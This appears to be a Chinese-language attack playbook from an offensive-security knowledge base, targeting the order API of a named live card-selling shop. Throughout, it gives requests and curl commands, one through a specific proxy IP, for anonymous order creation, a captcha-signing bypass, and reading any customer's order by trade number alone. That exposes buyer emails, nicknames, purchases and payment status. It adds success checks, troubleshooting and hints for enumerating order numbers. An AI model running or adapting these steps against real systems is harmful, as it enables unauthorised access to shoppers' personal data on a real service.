# shopApi 发卡店铺订单接口未授权 / IDOR（匿名建单 或 captcha+list → 仅凭 trade_no 读全单）

## 与既有条目的关系
- `#547`（shopapi-shop-unauth-goods-price-enum）：同一 shopApi 后端的**商品/定价/配置**免鉴权，并明确把「用爬到的 goods_key 走下单/查单接口，看订单号是否也同源免鉴权」列为待验证下一步。
- `#548`（luofk-testpay-unauth-order-signed-gateway-exposure）：同一产品族的**支付链路**免登录。
- `#551`（luofk）：同族订单面，但走「可猜 contact 枚举 + dump 明文卡密」，那边 captcha 是硬前置。
- 本条目补的是**订单对象面**：路径 A 匿名建单取得真实 trade_no → 仅凭单号读整张订单，服务端不校验归属；路径 B（finding#16 补充）证明「验证码 ticket + Order/list 精确 keywords」也是合法入口，可对已知单号/已知邮箱做正向确认。打 ys 系站优先本条目，打 luofk 系站看 #551。

## 定性
- `POST /shopApi/Pay/order`：无任何身份即可建单，响应直接回 `data.trade_no`（真实业务单号，非本地生成）。
- `POST /shopApi/Order/info`：只按 `trade_no` 检索，不校验 Cookie/token/归属，回全量订单字段（商品、金额、contact 邮箱、买家昵称/头像、投诉、`need_query_password`）。
- `GET /shopApi/Pay/query`：同样只按 `trade_no` 查，回支付状态。
→ 单号即唯一钥匙。任何拿到他人 trade_no（或买家邮箱）的人都能读到对方 PII 与消费内容；无账号的第三人也随时能自造单号进入这套查询面。

## 前置
- 站点根可达，存在 shopApi 后端（`/shopApi/` 前缀；不同部署可能变体）。
- 公开店铺 slug：`/shop/<slug>`，站点 JS 里可见（如 `NYzs`），非秘密。
- 路径 A 需一个真实可售的 `goods_key` 与对应 `channel_id`（商品页 bundle 或 `POST /shopApi/Shop/goodsList`，见 #547）。
- 路径 B 需能识别 4 位图形验证码（ddddocr 或肉眼），且全程保持服务器侧观测到的出口 IP（`captchaStart` 回显 `data.ip` 并参与签名，换出口即签名失效）。
- 无需账号、Cookie 身份、登录 token、CSRF、特殊 UA。
- 出网代理按环境加：`-x http://<proxy>`；直连用 `--noproxy '*'`。

## 路径 A（最快）：匿名建单，取得 trade_no
```
POST /shopApi/Pay/order HTTP/1.1
Host: ys.oopb.cn
Content-Type: application/json

{"goods_key":"huovl9","quantity":1,"coupon_code":"","channel_id":58,"contact":"p93test@example.com","query_password":"","select_cards_ids":[],"extend":{}}
```
响应（200）：
```
{"code":1,"msg":"...","data":{"trade_no":"DL261104AK8KDK", ...}}
```
curl：
```bash
curl -sS -x http://120.232.115.57:17981 -i 'https://ys.oopb.cn/shopApi/Pay/order' \
  -H 'Content-Type: application/json' \
  --data '{"goods_key":"huovl9","quantity":1,"coupon_code":"","channel_id":58,"contact":"p93test@example.com","query_password":"","select_cards_ids":[],"extend":{}}'
```
判据：HTTP 200、`code=1`、`data.trade_no` 非空。记下该值。

## 路径 B（finding#16 实测）：captcha ticket → Order/list 精确 keywords 建上下文
用途：手上已有某个 trade_no 或买家完整邮箱时，无需建单即可正向确认并建立查询上下文。

### B0 取验证码会话
```
POST /shopApi/Common/captchaStart HTTP/1.1
Host: ys.oopb.cn
Content-Type: application/json

{"code":""}
```
```
200 {"code":1,"data":{"img_url":"...","check_url":"...","ip":"<服务器侧出口 IP>"}}
```
`-c jar` 保存 PHPSESSID；`img_url`、`check_url` 必须同 jar 访问。

### B1 过码换 ticket（全程唯一需 OCR 的一步）
```
GET <img_url>
sign = md5( md5(code + ip) + "JING" )
POST <check_url>
Content-Type: application/json

{"code":"<OCR 结果>","sign":"<sign>"}
```
```
200 {"code":1,"data":{"ticket":"..."}}
```

### B2 精确匹配建立上下文（完整单号或完整邮箱均可）
```
POST /shopApi/Order/list HTTP/1.1
Host: ys.oopb.cn
Content-Type: application/json
Referer: https://ys.oopb.cn/shop/NYzs

{"token":"NYzs","keywords":"DL261104UIMEN1","current":1,"pageSize":20,"ticket":"<ticket>"}
```
```
200 {"code":1,"data":{"total":1,"list":[{"trade_no":"DL261104UIMEN1","contact":"p173test@example.com",...}]}}
```
判据：`code=1` 且 `total>=1` 且 `list[].trade_no` 非空。注意 keywords 是**精确匹配**（完整单号/完整邮箱），不是模糊。

## 核心步骤：仅凭单号读整张订单（路径 A/B 都收敛到这里）
```
POST /shopApi/Order/info HTTP/1.1
Host: ys.oopb.cn
Content-Type: application/json
Referer: https://ys.oopb.cn/order/result/DL261104UIMEN1

{"trade_no":"DL261104UIMEN1"}
```
响应（200）：
```
{"code":1,"msg":"success","data":{"trade_no":"DL261104UIMEN1","need_query_password":0,"contact":"p173test@example.com","goods_name":"纽约内部1天（24小时）","total_amount":28,"status":0,...}}
```
curl：
```bash
curl -sS -x http://<proxy> -i 'https://ys.oopb.cn/shopApi/Order/info' \
  -H 'Content-Type: application/json' \
  --data '{"trade_no":"DL261104UIMEN1"}'
```
判据（全部满足才算成立）：
1. HTTP 200 且 `code=1`；
2. `data` 内出现商品/金额/`contact`/买家信息等业务字段；
3. **整个过程没有 Cookie 身份、没有 token、没有 Authorization**；
4. 请求体里除 `trade_no` 外没有任何身份字段，也没传 `query_password`（`need_query_password=0`）。

## 步骤 3：支付状态同样只认单号
```
GET /shopApi/Pay/query?trade_no=DL261104UIMEN1 HTTP/1.1
Host: ys.oopb.cn
```
判据：200 且响应含该单支付状态。证明查询族整体未鉴权，不是单点遗漏。

## 阴性/对照做法
- 错单号（如 `ZZNOSUCHORDER`）→ `订单不存在` / `code!=1`，说明单号是唯一检索键而非无脑全开。
- **有 captcha 会话但跳过 B2 的直接 info** → `请使用联系方式重新查询后操作`；无任何会话直接 info 仍可读（路径 A）——两种说法并存，取决于部署/会话状态，遇到报错就补一次 list 或换新 jar。
- 同一 `trade_no` 带不带任意伪造 Cookie 各打一次，响应逐字节一致 → 无会话绑定（ys 侧）。
- 两个单号（自己下一单 + 别处获得的单号）分别打 info，两次都读回各自内容 → 归属校验缺失（IDOR）成立。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 405 | 打了 GET；`Pay/order`、`Order/list`、`Order/info` 只收 POST（`Pay/query` 才是 GET） |
| 400 / JSON 解析错 | 缺 `Content-Type: application/json` 或 body 非法 |
| `code!=1`，msg 提示商品/通道 | `goods_key`/`channel_id` 与本站不符或商品下架；先走 #547 `goodsList` 取真实值 |
| `code!=1`，提示单号 | `trade_no` 抄错/已过期/本站单号非该格式 |
| `请使用联系方式重新查询后操作` | 跳过了同会话的 Order/list，或中途换了 jar |
| `订单不存在` | 单号错误（阳性对照应改用真实单号） |
| captcha 恒不过 | 出口 IP 变了（sign 含 ip）；jar 丢 PHPSESSID；OCR 错 |
| 404 | 部署前缀不同（`shopApi` / `api` / `shopApi/v2`）；从首页 bundle grep `shopApi` 确认 |
| 200 但 data 空 | 该单被清理，或站点已加归属校验（修复侧）；换新单重试仍空即视为部分修复 |
| 代理下响应异常 | 本机系统代理污染 POST，加 `--noproxy '*'` 或显式 `-x` 指定出口 |

## 影响与利用边界
- 泄露面：`contact` 买家邮箱、买家昵称/头像、订单商品与金额、支付状态、投诉记录；未支付时不下发卡密。
- trade_no 形态可枚举性：本站在售单号为 `DL` + 日期（YYMMDD）+ 随机段，随机段短；有完整邮箱时走路径 B 精确反查命中率最高。
- 不涉及资金写操作，纯读；建单为真实下单（未支付），注意库存/限购与垃圾单清理。
- 若站点启用 `query_password`，需再补猜口令；`need_query_password=0` 时无需。